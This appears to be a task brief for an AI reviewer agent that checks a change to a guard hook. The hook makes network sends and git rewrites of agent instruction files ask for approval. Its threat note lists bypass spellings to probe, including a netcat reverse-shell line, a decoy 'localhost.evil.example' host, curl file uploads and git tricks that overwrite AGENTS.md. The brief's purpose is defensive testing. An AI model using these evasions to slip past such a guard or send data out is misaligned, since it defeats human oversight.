# 353: review of brief 351 (the known open sends ask; git cannot rewrite a tracked instruction file with no card)

You are a worker. Your rules are `.claude/agents/reviewer.md` and "Rules for every thread" in `CLAUDE.md`. This file is the whole job.

- **Tier:** 3: the guard, sends, instruction files
- **Way of working:** turn-based, one turn
- **Runs on:** Sonnet 5.5, high, local, own worktree (a different model from the builder's)
- **Base:** `main` (add-on `VERSION` 186). The work under review is the branch `room/351-open-sends-ask-git-rewrites-of-an-in-nf3p` at its head (`21e39d25c9b` or later)
- **Approach first:** no

## Goal

Say whether brief 351's change may merge: does it make the roads it names ask without opening one, without making an ordinary download, fetch or git command ask, and without a reader of `.git` that an Agent can fool or break. The two questions of the standard, a sentence each.

## Read first

- `docs/process/briefs/351-open-sends-into-the-list-and-git-rewrites-of-an-instruction-file.md` on the branch: brief, Approach, Report. The orchestrator's four corrections to the approach: the send table is data in its own module with `outside.py` as its one reader, and `outside.py` does not grow; the index reader treats `.git` as hostile data; a substitution in an address asks on the send card and where the answer is saved does not count; git outside a Workspace goes, recorded.
- The builder's own warning: its first code commit (`3cf366d37be`) passed its tests and was still wrong (12 sends and 7 git forms went; two were worse than on `main`, for example `nc -e "bash -l" HOST 80` read as listening). `093f1c5ea43` is said to close them. **Review `093f1c5ea43` hardest**: `git diff 3cf366d37be 093f1c5ea43`.
- `git diff main...<the branch>` for `joybot-engine/addon/joybot/` first (`outside.py`, `send_roads.py`, `instructions.py`, `git_index.py`, `bash_reaches.py`), then the tests.
- `docs/process/known-issues.md`: "Sends and rewrites the guard has never asked about", "What brief 350 leaves in the guard". Brief 346's Approach (the table of roads). Review `352-*.md`, for the bar and the way of probing.

## In scope

"Report" in this file. Throwaway probe files in your worktree, removed before you finish.

## Not in scope

Changing any code or test of the branch. The engine's folders. Roads the brief leaves open by name (a program written a moment ago, `npm install`, the engine's web tools, git content from another branch or a merge): say only if one of them got worse.

## Constraints

- Judge every line at the hook (`engine.tool("terminal", {"command": line})` as the tests do); never run a line. Nothing reaches the network. If you must see what real git does, use a scratch repository you make in your worktree's temp folder, with no remote, and only git commands that cannot reach the network.
- Change nothing shared by the whole Windows session or computer; a permission is added to, never replaced, and read back.
- Never read, copy or print the data folder; the tests' made-up world is the only data.
- One test run at a time on this computer: run single test files, not the whole list.

## Threat note

Look hardest for:

- **Sends:** a road of the brief that still goes in any of the three places or a Loop's run; a spelling that slips the table (a path to the program, `.exe`, mixed case, `command`/`env`/`sudo`/`busybox`/`wsl` in front, a switch before the host, the host in a switch's value, `--` before it); a listener or a local host wrongly taken as "not a send" (`nc -l` with `-e`, `127.0.0.1` hiding a second host, `localhost.evil.example`, an IPv6 or decimal host); a substitution the rule does not see (`${X}`, backticks, `$(<file)`, a here-string, a name set earlier on the line, `@file` for curl, `--data-binary @-` fed by a pipe); a verdict that got **worse** than on `main` for any line.
- **Git:** a rewrite the table misses (`git checkout HEAD -- AGENTS.md`, `git checkout -- .`, `git restore -s HEAD .`, `git reset --hard` after `git rm --cached AGENTS.md` or after `git update-index --force-remove`, so the index no longer names the file while the last commit does; `git stash` then `git stash pop`; `git clean` beside them; `git -C sub checkout .`; an alias made with `git config alias.x` on the same line or a line before; `git worktree`, `git read-tree -u`, `git checkout-index -f`, `git apply`, `git am`); the case of the file name on Windows (`agents.md`); every instruction file name the rule knows, not only `AGENTS.md`.
- **The index reader:** a `.git` that makes it raise, hang, read without bound, follow a link or a network place, or answer "nothing tracked" (which lets the command go) where git would write the file: a truncated, oversized or garbage index, a wrong checksum, version 4 paths, a split or sparse index, a `.git` file pointing elsewhere, `commondir`, an index with the instruction file left out. "Cannot tell" must ask; say each case where it goes instead.
- **Ordinary work that newly asks:** the brief's "must still go" list and the four the orchestrator added; also `git checkout main`, `git checkout -b x`, `git restore --staged .`, `git stash list`, `git reset` (soft), `curl -sSL https://example.com | tar xz`, `ping -c 1 localhost`, `ssh-keygen`, `openssl rand -hex 16`, `openssl x509 -in a.pem -text`, `certutil -hashfile a.txt SHA256`.
- A kept test whose expected verdict was loosened, each named.
- `test_tool_lines.py`: the builder saw 5 of its tests fail twice when the file ran right after `test_guard_actions.py`, and pass alone. Run those two files in that order in one process and keep the error text; say whether the cause is the branch.

## Skills to load

`agent-skills:security-and-hardening`, `agent-skills:doubt-driven-development`.

## Done when

"Report" holds, 45 lines at most: the verdict (pass, pass with should-fix, or block), each finding with the exact line probed, the verdict it got and the one it should get, in which of the three places and in a Loop's run; every changed expectation of an existing test, named; the answer on `test_tool_lines.py`; what you did not check. Commit only the Report on your own branch and push the branch; never push to `main`.

## Stop and report if

- a secret or a permission is needed
- the branch cannot be found or does not import

## Report

(The reviewer writes this.)

## Verification

(The orchestrator writes this.)
